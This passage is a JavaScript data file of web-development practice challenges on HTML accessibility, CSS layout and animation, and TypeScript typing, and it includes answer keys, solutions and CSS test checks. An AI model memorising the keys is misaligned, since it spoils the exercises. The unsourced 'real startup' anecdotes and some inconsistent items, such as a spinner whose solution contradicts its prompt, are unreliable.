import { FRONTEND_CHALLENGES } from './frontendChallenges.js';
import { AI_WORK } from './aiWork.js';
import { SOLO } from './solo.js';
import { FRONTEND_PRO } from './frontendPro.js';
import { WEB_PLUS } from './webPlus.js';
import { CRAFT_PLUS } from './craftPlus.js';
import { PHP_EXERCISES } from './phpExercises.js';
import { GO_EXERCISES } from './goExercises.js';
import { CSHARP_EXERCISES } from './csharpExercises.js';
import { RUBY_EXERCISES } from './rubyExercises.js';
import { KOTLIN_EXERCISES } from './kotlinExercises.js';
import { SWIFT_EXERCISES } from './swiftExercises.js';
import { RUST_EXERCISES } from './rustExercises.js';
import { SQL_EXERCISES } from './sqlExercises.js';
import { NODE_EXERCISES } from './nodeExercises.js';
export const CHALLENGES = [

  /* ============ HTML FUNDAMENTALS ============ */
  {
    id:'html-01', track:'html', type:'mcq', difficulty:'easy', concepts:['semantics','document-structure'],
    title:'Semantic sectioning',
    whyMatters:'A real startup shipped their blog with <div class="post"> everywhere — screen readers announced every article as "post" with no distinction, and an accessibility lawsuit followed.',
    prompt:'Which element is the most semantically correct container for a self-contained blog post that could be syndicated on its own?',
    options:[
      { text:'<div class="post">', correct:false },
      { text:'<article>', correct:true },
      { text:'<section>', correct:false },
      { text:'<aside>', correct:false }
    ],
    hints: [
      "Think about which element represents content that makes sense on its own, like a magazine article.",
      "A section is for grouping, but this element is specifically for distributable content."
    ],
    explanation:'<article> represents independent, distributable content. <section> groups thematically related content within a page but isn\'t independently distributable; <aside> is tangential content; a bare <div> carries no semantics at all.'
  },
  {
    id:'html-02', track:'html', type:'spot', difficulty:'easy', concepts:['accessibility','forms'],
    title:'Broken label association',
    whyMatters:'Inaccessible forms are the #1 accessibility lawsuit driver. Without proper label associations, screen reader users cannot fill out forms independently — a legal liability and a UX failure.',
    prompt:'This form field is inaccessible to screen readers because the label isn\'t programmatically tied to the input. Click the line that needs to change.',
    code:[
      '<form>',
      '  <p>Email address</p>',
      '  <input type="email" id="email" name="email">',
      '  <button type="submit">Subscribe</button>',
      '</form>'
    ],
    answerLine:1,
    hints:['The line with plain text `<p>Email address</p>` needs to become a `<label>` with a `for` attribute.', 'The `for` value must match the input\'s `id` attribute.'],
    explanation:'Line 2 uses a plain <p>, so nothing associates the visual label with the input. It should be `<label for="email">Email address</label>` — the `for` attribute must match the input\'s `id`.'
  },
  {
    id:'html-03', track:'html', type:'mcq', difficulty:'medium', concepts:['accessibility','semantics'],
    title:'ARIA landmark roles',
    whyMatters:'Multiple unnamed landmarks of the same type create a confusing experience for screen reader users, who rely on landmarks to navigate pages efficiently.',
    prompt:'A page has two <nav> elements: primary site navigation and pagination controls at the bottom. A screen reader user asks "how many navigation regions are there?" and hears "navigation" twice with no distinction. What\'s the minimal fix?',
    hints:['Visually identical elements can be distinguished by screen readers using accessible names.', 'Think about which ARIA attribute provides a descriptive label without changing the element type.'],
    options:[
      { text:'Add aria-label (or aria-labelledby) to each <nav> with a distinguishing name', correct:true },
      { text:'Replace one <nav> with a <div role="navigation">', correct:false },
      { text:'Wrap both in a single <nav> element', correct:false },
      { text:'Add tabindex="0" to both <nav> elements', correct:false }
    ],
    explanation:'Multiple landmarks of the same type need distinct accessible names via aria-label/aria-labelledby so assistive tech can announce "navigation, primary" vs "navigation, pagination". A div with role="navigation" is equivalent to <nav> and doesn\'t solve the ambiguity; tabindex is unrelated.'
  },
  {
    id:'html-04', track:'html', type:'fix', difficulty:'medium', concepts:['interactive-elements','semantics'],
    title:'Invalid nested interactive content',
    whyMatters:'Nesting interactive elements like <button> inside <a> causes unpredictable focus and click behavior across browsers, leading to untestable UI bugs and accessibility failures.',
    prompt:'This markup is invalid HTML and will cause unpredictable focus/click behavior in real browsers. Pick the fix that actually resolves it.',
    hints:['Interactive elements (button, a, input, select) cannot be nested inside each other per the HTML spec.', 'Make the card a plain container, and give the action its own real <button> next to the link. (Avoid div role="button": it would still hold a link, and you lose free keyboard support.)'],
    solutionCode:'<div class="card">\n  <h3>Upgrade plan</h3>\n  <button type="button">Upgrade</button>\n  <a href="/pricing">Compare plans</a>\n</div>',
    code:[
      '<button class="card">',
      '  <h3>Upgrade plan</h3>',
      '  <a href="/pricing">Compare plans</a>',
      '</button>'
    ],
    options:[
      { text:'Make the outer element a plain <div class="card">, and put a real <button> for the action next to the <a> link', correct:true },
      { text:'Change the outer <button> to <div role="button" tabindex="0"> and keep the link inside it', correct:false },
      { text:'Add `pointer-events: none` to the inner <a>', correct:false },
      { text:'Add `event.stopPropagation()` only, keep both elements as-is', correct:false },
      { text:'Nest the <button> inside the <a> instead', correct:false }
    ],
    explanation:'Interactive elements cannot be nested inside each other (a link inside a button is invalid). Browsers repair it unpredictably, and keyboard users can\'t tell which one has focus. The fix is a plain container (div or article) holding two separate controls: a real <button> for the action and an <a> for the link. A div with role="button" around the link would still nest interactive content and would need hand-made keyboard support.'
  },
  {
    id:'html-05', track:'html', type:'mcq', difficulty:'gotcha', concepts:['accessibility','semantics'],
    title:'Document structure gotcha',
    whyMatters:'Screen readers, browser extensions, translation tools, and data-export scripts all rely on <th> to identify headers. Using <td> with bold CSS breaks every non-visual consumer of the table.',
    prompt:'A table\'s header row uses <td> instead of <th>, but visually it\'s bold and looks identical to a proper header. Why does this actually matter?',
    hints:['CSS styling is a visual-only layer — assistive technology reads the semantic element, not the visual appearance.', 'Which consumers of your HTML cannot see the CSS but rely on the element type?'],
    options:[
      { text:'It doesn\'t matter as long as CSS makes it look right', correct:false },
      { text:'Screen readers can\'t announce column/row header associations, and the cells lose their implicit `scope`-based semantics for sighted-plus-AT and print/CSV re-parsing tools', correct:true },
      { text:'<td> elements can\'t be styled with `font-weight: bold`', correct:false },
      { text:'Browsers will throw a rendering error and refuse to display the table', correct:false }
    ],
    explanation:'HTML semantics are read by more than eyes: screen readers, browser extensions, translation tools, and data-scraping/export tools all rely on <th> to know which cells are headers. Visual styling is a completely separate layer from semantic meaning — matching one without the other is a classic accessibility gotcha.'
  },

  /* ============ CSS FUNDAMENTALS & LAYOUT ============ */
  {
    id:'css-01', track:'css', type:'mcq', difficulty:'easy', concepts:['specificity','cascade'],
    title:'Specificity showdown',
    whyMatters:'A developer once spent 3 hours debugging why their nav links wouldn\'t turn red — the ID selector in the global stylesheet was silently winning. Specificity bugs are the #1 CSS support ticket.',
    prompt:'Given `#nav .link { color: blue; }` and `.link { color: red; }` on the same element, which color wins?',
    hints:['CSS specificity is calculated as a weighted score: inline > ID > class > element.', 'An ID selector beats any number of class selectors, regardless of source order.'],
    options:[
      { text:'red — later rule wins', correct:false },
      { text:'blue — an ID selector beats a class selector regardless of source order', correct:true },
      { text:'It depends on which stylesheet loads last', correct:false },
      { text:'Neither applies; the browser default is used', correct:false }
    ],
    explanation:'Specificity is calculated per selector, not by source order, when both rules could apply. #nav .link has an ID (worth more than any number of classes) plus a class, beating .link\'s single class outright.'
  },
  {
    id:'css-02', track:'css', type:'spot', difficulty:'easy', concepts:['box-model'],
    title:'Box model overflow bug',
    whyMatters:'The box-model content-box default is the #1 cause of unexpected layout overflow in CSS. Every developer hits this when adding padding to a width-constrained element.',
    prompt:'This card is meant to be exactly 200px wide, but it renders wider than its siblings because of the box model. Click the line responsible.',
    hints:['The box-sizing property controls whether width includes padding and border.', 'content-box adds padding and border ON TOP of the width value.'],
    code:[
      '.card {',
      '  width: 200px;',
      '  padding: 20px;',
      '  border: 2px solid #333;',
      '  box-sizing: content-box;',
      '}'
    ],
    answerLine:4,
    explanation:'With `box-sizing: content-box` (the default), width applies only to the content box — padding and border are added on top, so the rendered width is 200 + 40 + 4 = 244px. Setting `box-sizing: border-box` would make 200px the true rendered width including padding and border.'
  },
  {
    id:'css-03', track:'css', type:'mcq', difficulty:'medium', concepts:['flexbox','grid','layout'],
    title:'Flexbox vs Grid',
    whyMatters:'Choosing the wrong layout tool leads to brittle CSS hacks. This exact Flexbox-vs-Grid decision is the most common layout architecture question in real projects.',
    prompt:'You need a photo gallery where items should wrap into rows AND align into a strict column grid so items in row 2 line up under items in row 1 even with mixed content heights. Which is the better default tool?',
    hints:['Flexbox is one-dimensional (row OR column). Grid is two-dimensional (row AND column).', 'If items in different rows must align vertically, you need grid\'s explicit column tracks.'],
    options:[
      { text:'Flexbox with `flex-wrap: wrap`', correct:false },
      { text:'CSS Grid with defined columns (e.g. `grid-template-columns: repeat(auto-fill, minmax(160px,1fr))`)', correct:true },
      { text:'Floats with `clear: both`', correct:false },
      { text:'Absolute positioning with manually calculated offsets', correct:false }
    ],
    explanation:'Flexbox is one-dimensional — wrapped flex items don\'t align into a shared column grid across rows (row 2\'s column widths are independent of row 1\'s). Grid is explicitly two-dimensional and guarantees column alignment across rows, which is exactly this requirement.'
  },
  {
    id:'css-04', track:'css', type:'fix', difficulty:'hard', concepts:['stacking-context'],
    title:'Stacking context trap',
    whyMatters:'z-index is the most misunderstood CSS property. Stacking context bugs cause visible UI failures that developers chase for hours, piling on higher z-index values that never help.',
    prompt:'A modal with `z-index: 9999` is still rendering behind the page header. The header has a lower z-index. What\'s actually going on, and what\'s the fix?',
    hints:['Look at properties that create new stacking contexts: transform, opacity < 1, filter, will-change.', 'A stacking context traps its children — z-index inside a context only applies relative to siblings within that same context.'],
    solutionCode:'.header { position: relative; z-index: 10; /* remove transform: translateZ(0) */ } .modal { position: fixed; z-index: 9999; }',
    code:[
      '.header {',
      '  position: relative;',
      '  z-index: 10;',
      '  transform: translateZ(0);',
      '}',
      '.modal {',
      '  position: fixed;',
      '  z-index: 9999;',
      '}'
    ],
    options:[
      { text:'The header\'s `transform` creates a new stacking context, so its z-index:10 is compared against siblings within its parent rather than globally — the fix is to remove the unnecessary transform (or restructure so .modal isn\'t trapped inside a lower stacking context)', correct:true },
      { text:'z-index only works on elements with `position: absolute`, never `fixed`', correct:false },
      { text:'The modal\'s z-index needs to be even higher, like 99999', correct:false },
      { text:'CSS evaluates z-index alphabetically by class name when values are close', correct:false }
    ],
    explanation:'Any element with a `transform` (among other properties like `filter`, `opacity < 1`, or `will-change`) creates a new stacking context. If .modal is rendered as a descendant of an ancestor that\'s itself trapped in a lower stacking context than .header, raising the modal\'s own z-index number does nothing — stacking contexts are compared as whole units, not by digging into their children\'s raw z-index values. Piling on a bigger number is the classic symptom-chasing non-fix.'
  },
  {
    id:'css-05', track:'css', type:'mcq', difficulty:'gotcha', concepts:['custom-properties','cascade'],
    title:'Custom properties & cascade',
    whyMatters:'CSS custom properties look like normal properties but behave like scoped variables. Misunderstanding this leads to unused custom properties that never take effect despite being "set" at the right cascade level.',
    prompt:'`--brand-color` is defined on `:root` as blue, and overridden to red inside `.dark-mode`. An element inside `.dark-mode` has inline style `style="--brand-color: green"` but is NOT inside a `.themed` wrapper that actually consumes the variable via `color: var(--brand-color)`. What color does the text render as?',
    hints:['A custom property declaration has NO rendering effect unless something uses var() to read it.', 'The element consuming the variable via var() is what determines which cascade level "wins."'],
    options:[
      { text:'Green, because inline styles always win', correct:false },
      { text:'Whatever the element\'s own computed color would be without --brand-color at all — an unused custom property has no visual effect regardless of cascade order', correct:true },
      { text:'Red, because .dark-mode is more specific than :root', correct:false },
      { text:'Blue, because :root always takes priority', correct:false }
    ],
    explanation:'Custom properties are inert data until something actually reads them with var(). Cascade and inheritance rules still apply to determine *which value* --brand-color resolves to at that element, but if nothing in that element\'s own rule (or an inherited rule applied to it) does `property: var(--brand-color)`, the variable being set has zero rendering effect there. This trips people up because it looks like a normal CSS property but behaves like a scoped variable.'
  },

  /* ============ CSS ANIMATIONS ============ */
  {
    id:'css-anim-01', track:'css-anim', type:'css-code', difficulty:'easy', concepts:['transitions','transforms'],
    title:'Hamburger to X Menu',
    whyMatters:'The hamburger-to-X transition is the most common mobile menu pattern. Tests your understanding of transforms and pseudo-elements for hover states.',
    prompt:'Complete getStyles() to return CSS that makes a 3-line hamburger icon animate to an X on hover. Requirements:\n- 3 horizontal lines stacked vertically\n- On hover, top and bottom lines rotate to form an X\n- Middle line fades out\n- Smooth 0.3s transition on all lines',
    functionSignature:'function getStyles()',
    starterCode:'function getStyles() {\n  return `\n/* Write your CSS here */\n.hamburger { ... }\n.hamburger .line { ... }\n.hamburger:hover .line:nth-child(1) { ... }\n.hamburger:hover .line:nth-child(2) { ... }\n.hamburger:hover .line:nth-child(3) { ... }\n  `;\n}',
    testCases:[
      {
        input:[], expected:true,
        description:'Hamburger lines exist',
        cssChecks:[
          { type:'hasSelector', value:'.hamburger .line' }
        ]
      },
      {
        input:[], expected:true,
        description:'Hover rotates top line',
        cssChecks:[
          { type:'hasDeclaration', selector:'.hamburger:hover .line:nth-child(1)', property:'transform', value:'rotate' },
          { type:'hasDeclaration', selector:'.hamburger:hover .line:nth-child(3)', property:'transform', value:'rotate' }
        ]
      },
      {
        input:[], expected:true,
        description:'Middle line fades on hover',
        cssChecks:[
          { type:'hasDeclaration', selector:'.hamburger:hover .line:nth-child(2)', property:'opacity', value:'0' }
        ]
      },
      {
        input:[], expected:true,
        description:'Smooth transition on all lines',
        cssChecks:[
          { type:'hasDeclaration', selector:'.hamburger .line', property:'transition', value:'0.3' }
        ]
      }
    ],
    hints:['Use transform: rotate() on :nth-child(1) and (3) with opposite angles.', 'Middle line (2) just needs opacity: 0 on hover.', 'Add transition: all 0.3s ease to .hamburger .line'],
    solutionCode:'function getStyles() { return `.hamburger { display:flex; flex-direction:column; gap:5px; cursor:pointer; width:30px; } .hamburger .line { width:100%; height:3px; background:#333; border-radius:2px; transition:all 0.3s ease; transform-origin:center; } .hamburger:hover .line:nth-child(1) { transform:rotate(45deg) translateY(8px); } .hamburger:hover .line:nth-child(2) { opacity:0; } .hamburger:hover .line:nth-child(3) { transform:rotate(-45deg) translateY(-8px); }`; }',
    explanation:'Each line gets a transition. On hover: line 1 rotates +45deg and translates down, line 2 fades out, line 3 rotates -45deg and translates up — forming an X from 3 lines.'
  },
  {
    id:'css-anim-02', track:'css-anim', type:'css-code', difficulty:'easy', concepts:['keyframes','animation'],
    title:'Spinning Loader',
    whyMatters:'Loading spinners are the most common CSS animation. Tests @keyframes, infinite iteration, and border-radius tricks.',
    prompt:'Complete getStyles() to return CSS for a spinning circle loader. Requirements:\n- Circular shape (border-radius trick)\n- Spins 360deg infinitely\n- Takes 1s per rotation\n- Border-bottom should be a different color from the rest for a loading effect',
    functionSignature:'function getStyles()',
    starterCode:'function getStyles() {\n  return `\n.spinner { ... }\n@keyframes spin { ... }\n  `;\n}',
    testCases:[
      {
        input:[], expected:true, description:'Spinner class defined',
        cssChecks:[{ type:'hasSelector', value:'.spinner' }]
      },
      {
        input:[], expected:true, description:'@keyframes spin exists',
        cssChecks:[{ type:'hasKeyframe', value:'spin' }]
      },
      {
        input:[], expected:true, description:'Animation applied to spinner',
        cssChecks:[{ type:'hasDeclaration', selector:'.spinner', property:'animation', value:'spin' }]
      },
      {
        input:[], expected:true, description:'Animation duration is ~1s',
        cssChecks:[{ type:'hasDeclaration', selector:'.spinner', property:'animation', value:'1s' }]
      },
      {
        input:[], expected:true, description:'Infinite iteration',
        cssChecks:[{ type:'hasDeclaration', selector:'.spinner', property:'animation', value:'infinite' }]
      },
      {
        input:[], expected:true, description:'Border-radius makes it circular',
        cssChecks:[{ type:'hasDeclaration', selector:'.spinner', property:'border-radius', value:'50%' }]
      }
    ],
    hints:['Use @keyframes spin { to { transform: rotate(360deg); } }', 'Set border: 4px solid #ccc and border-bottom-color: #333 for the loading effect', 'Add animation: spin 1s linear infinite to .spinner'],
    solutionCode:'function getStyles() { return `.spinner { width:40px; height:40px; border:4px solid #ddd; border-top-color:#333; border-radius:50%; animation:spin 1s linear infinite; } @keyframes spin { to { transform:rotate(360deg); } }`; }',
    explanation:'border-radius: 50% makes the square a circle. Only border-top-color is different for the loading spinner effect. @keyframes spin { to { transform: rotate(360deg); } } is enough — from is implied as 0deg.'
  },
  {
    id:'css-anim-03', track:'css-anim', type:'css-code', difficulty:'medium', concepts:['keyframes','animation'],
    title:'Pulsing Glow Button',
    whyMatters:'Pulse effects are used for CTAs, notifications, and live indicators. Tests box-shadow animation and scale transforms.',
    prompt:'Complete getStyles() to return CSS for a pulsing glow button. Requirements:\n- Button scales between 1 and 1.05\n- Box-shadow color pulses from semi-transparent to solid\n- Animation runs continuously\n- Smooth easing (ease-in-out)',
    functionSignature:'function getStyles()',
    starterCode:'function getStyles() {\n  return `\n.pulse-btn { ... }\n@keyframes pulse { ... }\n  `;\n}',
    testCases:[
      {
        input:[], expected:true, description:'Button class defined',
        cssChecks:[{ type:'hasSelector', value:'.pulse-btn' }]
      },
      {
        input:[], expected:true, description:'@keyframes pulse exists',
        cssChecks:[{ type:'hasKeyframe', value:'pulse' }]
      },
      {
        input:[], expected:true, description:'Animation applied to button',
        cssChecks:[{ type:'hasDeclaration', selector:'.pulse-btn', property:'animation', value:'pulse' }]
      },
      {
        input:[], expected:true, description:'Box-shadow animated',
        cssChecks:[{ type:'hasDeclaration', selector:'.pulse-btn', property:'animation', value:'pulse' }]
      },
      {
        input:[], expected:true, description:'transform: scale in keyframes',
        cssChecks:[{ type:'hasSelector', value:'scale' }]
      },
      {
        input:[], expected:true, description:'box-shadow in keyframes',
        cssChecks:[{ type:'hasSelector', value:'box-shadow' }]
      }
    ],
    hints:['@keyframes pulse { 0% { ... } 50% { ... } 100% { ... } } — at 50% scale up and intensify the shadow', 'cursor: pointer and padding: 12px 24px make it feel like a real button'],
    solutionCode:'function getStyles() { return `.pulse-btn { padding:12px 24px; background:#007bff; color:#fff; border:none; border-radius:6px; cursor:pointer; animation:pulse 2s ease-in-out infinite; } @keyframes pulse { 0%{transform:scale(1);box-shadow:0 0 0 0 rgba(0,123,255,0.7)} 50%{transform:scale(1.05);box-shadow:0 0 20px 5px rgba(0,123,255,0.4)} 100%{transform:scale(1);box-shadow:0 0 0 0 rgba(0,123,255,0)} }`; }',
    explanation:'Multi-step keyframes (0%, 50%, 100%) create the pulse rhythm. Scale + box-shadow animate together for the "breathing" glow effect. Infinite loop keeps it going.'
  },
  {
    id:'css-anim-04', track:'css-anim', type:'css-code', difficulty:'medium', concepts:['transitions','transforms'],
    title:'Sliding Side Panel',
    whyMatters:'Slide-in sidebars are ubiquitous in dashboards and mobile navs. Tests transition, transform, and toggle class patterns.',
    prompt:'Complete getStyles() to return CSS for a panel that slides in from the right on hover. Requirements:\n- Panel starts off-screen (translateX 100%)\n- On parent hover, slides to translateX(0)\n- Smooth 0.4s transition\n- Fixed width 300px, full height',
    functionSignature:'function getStyles()',
    starterCode:'function getStyles() {\n  return `\n.panel-container { ... }\n.side-panel { ... }\n.panel-container:hover .side-panel { ... }\n  `;\n}',
    testCases:[
      {
        input:[], expected:true, description:'Container and panel exist',
        cssChecks:[{ type:'hasSelector', value:'.side-panel' }]
      },
      {
        input:[], expected:true, description:'Panel initially off-screen right',
        cssChecks:[{ type:'hasDeclaration', selector:'.side-panel', property:'transform', value:'translateX(100%)' }]
      },
      {
        input:[], expected:true, description:'Hover slides panel in',
        cssChecks:[{ type:'hasDeclaration', selector:'.panel-container:hover .side-panel', property:'transform', value:'translateX(0)' }]
      },
      {
        input:[], expected:true, description:'Transition on transform',
        cssChecks:[{ type:'hasDeclaration', selector:'.side-panel', property:'transition', value:'0.4s' }]
      },
      {
        input:[], expected:true, description:'Panel is fixed height (100%)',
        cssChecks:[{ type:'hasDeclaration', selector:'.side-panel', property:'height', value:'100%' }]
      }
    ],
    hints:['.side-panel { position: fixed; top: 0; right: 0; width: 300px; } with transform: translateX(100%) hides it off-screen', 'On hover, transform: translateX(0) brings it in', 'transition: transform 0.4s ease on the panel'],
    solutionCode:'function getStyles() { return `.panel-container { position:relative; } .side-panel { position:fixed; top:0; right:0; width:300px; height:100%; background:#fff; box-shadow:-4px 0 12px rgba(0,0,0,0.1); transform:translateX(100%); transition:transform 0.4s ease; } .panel-container:hover .side-panel { transform:translateX(0); }`; }',
    explanation:'translateX(100%) pushes the panel fully off-screen to the right. Hovering the container changes it to translateX(0). The transition on .side-panel animates the transform smoothly.'
  },
  {
    id:'css-anim-05', track:'css-anim', type:'css-code', difficulty:'medium', concepts:['keyframes','animation-delay'],
    title:'Fade-In Card Grid',
    whyMatters:'Staggered fade-in animations create polished page loads. Tests animation-delay, opacity, and multi-element selectors.',
    prompt:'Complete getStyles() to return CSS for cards that fade in with a staggered delay. Requirements:\n- Cards start invisible (opacity 0, translateY 20px)\n- Each card fades in with 0.1s delay between them using nth-child\n- Animation takes 0.6s and ends at opacity 1, translateY(0)\n- animation-fill-mode: forwards so they stay visible',
    functionSignature:'function getStyles()',
    starterCode:'function getStyles() {\n  return `\n.card { ... }\n@keyframes fadeUp { ... }\n.card:nth-child(1) { ... }\n.card:nth-child(2) { ... }\n.card:nth-child(3) { ... }\n  `;\n}',
    testCases:[
      {
        input:[], expected:true, description:'Card class defined',
        cssChecks:[{ type:'hasSelector', value:'.card' }]
      },
      {
        input:[], expected:true, description:'@keyframes fadeUp exists',
        cssChecks:[{ type:'hasKeyframe', value:'fadeUp' }]
      },
      {
        input:[], expected:true, description:'Cards use fadeUp animation',
        cssChecks:[{ type:'hasDeclaration', selector:'.card', property:'animation', value:'fadeUp' }]
      },
      {
        input:[], expected:true, description:'Animation-fill-mode: forwards',
        cssChecks:[{ type:'hasDeclaration', selector:'.card', property:'animation-fill-mode', value:'forwards' }]
      },
      {
        input:[], expected:true, description:'Staggered delay on cards',
        cssChecks:[{ type:'hasDeclaration', selector:'.card:nth-child(2)', property:'animation-delay', value:'0.1s' }]
      },
      {
        input:[], expected:true, description:'At least 3 delay levels',
        cssChecks:[{ type:'countSelectors', value:'animation-delay', op:'>=', count:3 }]
      }
    ],
    hints:['@keyframes fadeUp { from { opacity:0; transform:translateY(20px) } to { opacity:1; transform:translateY(0) } }', '.card:nth-child(1) { animation-delay: 0s } .card:nth-child(2) { animation-delay: 0.1s } .card:nth-child(3) { animation-delay: 0.2s }', 'animation-fill-mode: forwards keeps cards visible after animation ends'],
    solutionCode:'function getStyles() { return `.card { opacity:0; animation:fadeUp 0.6s ease forwards; } .card:nth-child(1) { animation-delay:0s; } .card:nth-child(2) { animation-delay:0.1s; } .card:nth-child(3) { animation-delay:0.2s; } @keyframes fadeUp { from{opacity:0;transform:translateY(20px)} to{opacity:1;transform:translateY(0)} }`; }',
    explanation:'Cards start invisible (opacity:0, translateY(20px)). The fadeUp keyframe animates them to visible. nth-child selectors add staggered delays. animation-fill-mode: forwards preserves the final keyframe state.'
  },
  {
    id:'css-anim-06', track:'css-anim', type:'css-code', difficulty:'hard', concepts:['keyframes','transforms','cubic-bezier'],
    title:'Bouncing Ball',
    whyMatters:'Bouncing animations test timing functions and multi-step keyframes. Cubic-bezier is required for realistic physics.',
    prompt:'Complete getStyles() to return CSS for a ball that bounces continuously. Requirements:\n- Ball moves up and down\n- Uses cubic-bezier for realistic bounce easing\n- Squishes at the bottom of the bounce (scaleX wider, scaleY shorter)\n- Infinite loop',
    functionSignature:'function getStyles()',
    starterCode:'function getStyles() {\n  return `\n.ball { ... }\n@keyframes bounce { ... }\n  `;\n}',
    testCases:[
      {
        input:[], expected:true, description:'Ball and keyframes exist',
        cssChecks:[{ type:'hasSelector', value:'.ball' }, { type:'hasKeyframe', value:'bounce' }]
      },
      {
        input:[], expected:true, description:'Animation applied to ball',
        cssChecks:[{ type:'hasDeclaration', selector:'.ball', property:'animation', value:'bounce' }]
      },
      {
        input:[], expected:true, description:'Uses cubic-bezier timing',
        cssChecks:[{ type:'hasDeclaration', selector:'.ball', property:'animation', value:'cubic-bezier' }]
      },
      {
        input:[], expected:true, description:'Infinite loop',
        cssChecks:[{ type:'hasDeclaration', selector:'.ball', property:'animation', value:'infinite' }]
      },
      {
        input:[], expected:true, description:'Scale transform in keyframes (squish)',
        cssChecks:[{ type:'hasSelector', value:'scale' }]
      },
      {
        input:[], expected:true, description:'Translate in keyframes (bounce)',
        cssChecks:[{ type:'hasSelector', value:'translateY' }]
      }
    ],
    hints:['Use @keyframes with 0%, 50% (top), 80% (falling), 100% (bottom) for realistic bounce', 'At 100%: transform: translateY(200px) scaleX(1.2) scaleY(0.8) gives the squish effect', 'cubic-bezier(0.25, 0.1, 0.25, 1) gives smooth deceleration on the way up'],
    solutionCode:'function getStyles() { return `.ball { width:40px; height:40px; background:#ff6b6b; border-radius:50%; animation:bounce 1s cubic-bezier(0.25,0.1,0.25,1) infinite; } @keyframes bounce { 0%{transform:translateY(0) scaleX(1) scaleY(1)} 50%{transform:translateY(100px) scaleX(1) scaleY(1)} 80%{transform:translateY(180px) scaleX(1.1) scaleY(0.9)} 100%{transform:translateY(200px) scaleX(1.2) scaleY(0.8)} }`; }',
    explanation:'Multi-stop keyframes create realistic bounce: up → peak → falling → squish at bottom. The squish uses scaleX (wider) + scaleY (shorter). cubic-bezier timing makes acceleration/deceleration feel natural.'
  },
  {
    id:'css-anim-07', track:'css-anim', type:'css-code', difficulty:'hard', concepts:['keyframes','animation','steps'],
    title:'Typing Text Effect',
    whyMatters:'Typewriter effects are popular for hero sections and terminal UIs. Tests CSS animation with steps() timing and overflow tricks.',
    prompt:'Complete getStyles() to return CSS for a typewriter typing animation. Requirements:\n- Text appears one character at a time (typewriter style)\n- Blinking cursor at the end\n- Uses steps() timing function for character-by-character reveal\n- Overflow hidden to hide untyped text\n- Border-right creates the cursor',
    functionSignature:'function getStyles()',
    starterCode:'function getStyles() {\n  return `\n.typewriter { ... }\n@keyframes typing { ... }\n@keyframes blink { ... }\n  `;\n}',
    testCases:[
      {
        input:[], expected:true, description:'Typewriter and keyframes exist',
        cssChecks:[{ type:'hasSelector', value:'.typewriter' }, { type:'hasKeyframe', value:'typing' }]
      },
      {
        input:[], expected:true, description:'Overflow hidden on typewriter',
        cssChecks:[{ type:'hasDeclaration', selector:'.typewriter', property:'overflow', value:'hidden' }]
      },
      {
        input:[], expected:true, description:'White-space nowrap',
        cssChecks:[{ type:'hasDeclaration', selector:'.typewriter', property:'white-space', value:'nowrap' }]
      },
      {
        input:[], expected:true, description:'Steps() timing for typing',
        cssChecks:[{ type:'hasDeclaration', selector:'.typewriter', property:'animation', value:'steps' }]
      },
      {
        input:[], expected:true, description:'Border-right for cursor',
        cssChecks:[{ type:'hasDeclaration', selector:'.typewriter', property:'border-right', value:'solid' }]
      },
      {
        input:[], expected:true, description:'Blink keyframe exists for cursor',
        cssChecks:[{ type:'hasKeyframe', value:'blink' }]
      },
      {
        input:[], expected:true, description:'Width animates from 0 to full',
        cssChecks:[{ type:'hasSelector', value:'width' }]
      }
    ],
    hints:['@keyframes typing { from { width: 0 } to { width: 100% } } with animation: typing 3s steps(20) forwards', '@keyframes blink { 50% { border-color: transparent } } with animation: blink 0.5s step-end infinite', 'The key is steps(20) — it divides the animation into 20 discrete steps, one per character'],
    solutionCode:'function getStyles() { return `.typewriter { overflow:hidden; white-space:nowrap; border-right:3px solid #333; width:0; animation:typing 3s steps(20) forwards, blink 0.5s step-end infinite; font-family:monospace; font-size:20px; } @keyframes typing { from{width:0} to{width:100%} } @keyframes blink { 50%{border-color:transparent} }`; }',
    explanation:'width: 0 → 100% with steps(20) reveals 20 characters one at a time. border-right is the cursor. The blink keyframe toggles border-color transparent at 50% for a blinking effect. step-end makes the blink instant.'
  },


  /* ============ TYPESCRIPT ============ */
  {
    id:'ts-01', track:'ts', type:'mcq', difficulty:'easy', concepts:['inference','literal-types'],
    title:'Inference gotcha',
    whyMatters:'A team\'s entire form validation library broke because `const`-inferred literal types widened unexpectedly when moved to `let` — every single `set` function rejected its own valid values.',
    prompt:'What type does TypeScript infer for `let x = 5;` versus `const y = 5;`?',
    hints:['Think about whether a let binding can be reassigned and what that means for type widening.', 'const guarantees the value never changes, so TypeScript can infer a more specific type.'],
    options:[
      { text:'Both infer as `number`', correct:false },
      { text:'`x` infers as `number`, but `y` infers as the literal type `5`', correct:true },
      { text:'Both infer as the literal type `5`', correct:false },
      { text:'Both infer as `any` unless annotated', correct:false }
    ],
    explanation:'TypeScript widens `let` bindings to their general type (`number`) since the value can be reassigned, but keeps `const` bindings narrowed to the literal type (`5`) since it can never change. This affects downstream inference in object literals and function returns too.'
  },
  {
    id:'ts-02', track:'ts', type:'spot', difficulty:'easy', concepts:['any','type-safety'],
    title:'`any` swallowing safety',
    whyMatters:'Implicit `any` is the #1 way TypeScript\'s safety is silently disabled. Real bugs caught by "but I typed the return type!" thinking — the input type matters too.',
    prompt:'This function is supposed to be fully type-safe, but a silent `any` defeats the checker. Click the line responsible.',
    hints:['Look at the function parameters — are they typed?', 'A missing type annotation on a parameter makes it `any`, which infects every usage inside the function body.'],
    code:[
      'function getUserId(response): number {',
      '  const data = JSON.parse(response.body);',
      '  return data.user.id;',
      '}'
    ],
    answerLine:0,
    explanation:'`response` has no type annotation, so it implicitly becomes `any` (with `noImplicitAny` off) — every property access on it, including `.body`, is unchecked. The return type annotation on the function doesn\'t protect the *inputs*, only claims about the output, so `data.user.id` could be anything at runtime with zero compiler warning.'
  },
  {
    id:'ts-03', track:'ts', type:'mcq', difficulty:'medium', concepts:['any','unknown','type-safety'],
    title:'`any` vs `unknown`',
    whyMatters:'Using `any` for API response data is the most common TypeScript lint violation in production. It disables type checking on the very data most likely to have unexpected shapes.',
    prompt:'You\'re typing a function that parses untrusted JSON from an API. Why prefer `unknown` over `any` for the parsed result?',
    hints:['With `any`, you can call ANY method on the value without TypeScript complaining. Is that safe for untrusted data?', '`unknown` requires type narrowing before use — which is exactly the discipline you want for external data.'],
    options:[
      { text:'`unknown` is faster at runtime', correct:false },
      { text:'`unknown` forces a type check or assertion before you can use the value in any specific way, while `any` lets you call/access anything on it with zero compiler pushback', correct:true },
      { text:'There\'s no real difference; `unknown` is just a stylistic alias for `any`', correct:false },
